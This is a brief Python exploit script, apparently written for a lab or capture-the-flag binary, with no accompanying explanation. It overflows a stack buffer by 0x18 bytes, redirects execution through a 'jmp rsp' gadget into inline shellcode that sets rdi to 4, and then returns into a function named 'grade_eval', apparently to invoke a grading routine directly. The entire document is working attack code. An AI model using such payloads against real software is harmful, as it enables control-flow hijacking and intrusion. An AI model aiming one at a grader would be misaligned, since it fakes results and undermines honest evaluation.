import sys, struct

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

offset      = 0x18
jmp_rsp     = 0x0000000000401e0b  
grade_eval  = 0x0000000000401a87   

sc = b"\x6a\x04\x5f\x48\x83\xc4\x08\xc3" 

payload  = b"A" * offset
payload += p64(jmp_rsp)          
payload += sc                    
payload += p64(grade_eval)[:-1]    

assert b'\n' not in payload
sys.stdout.buffer.write(payload + b'\n')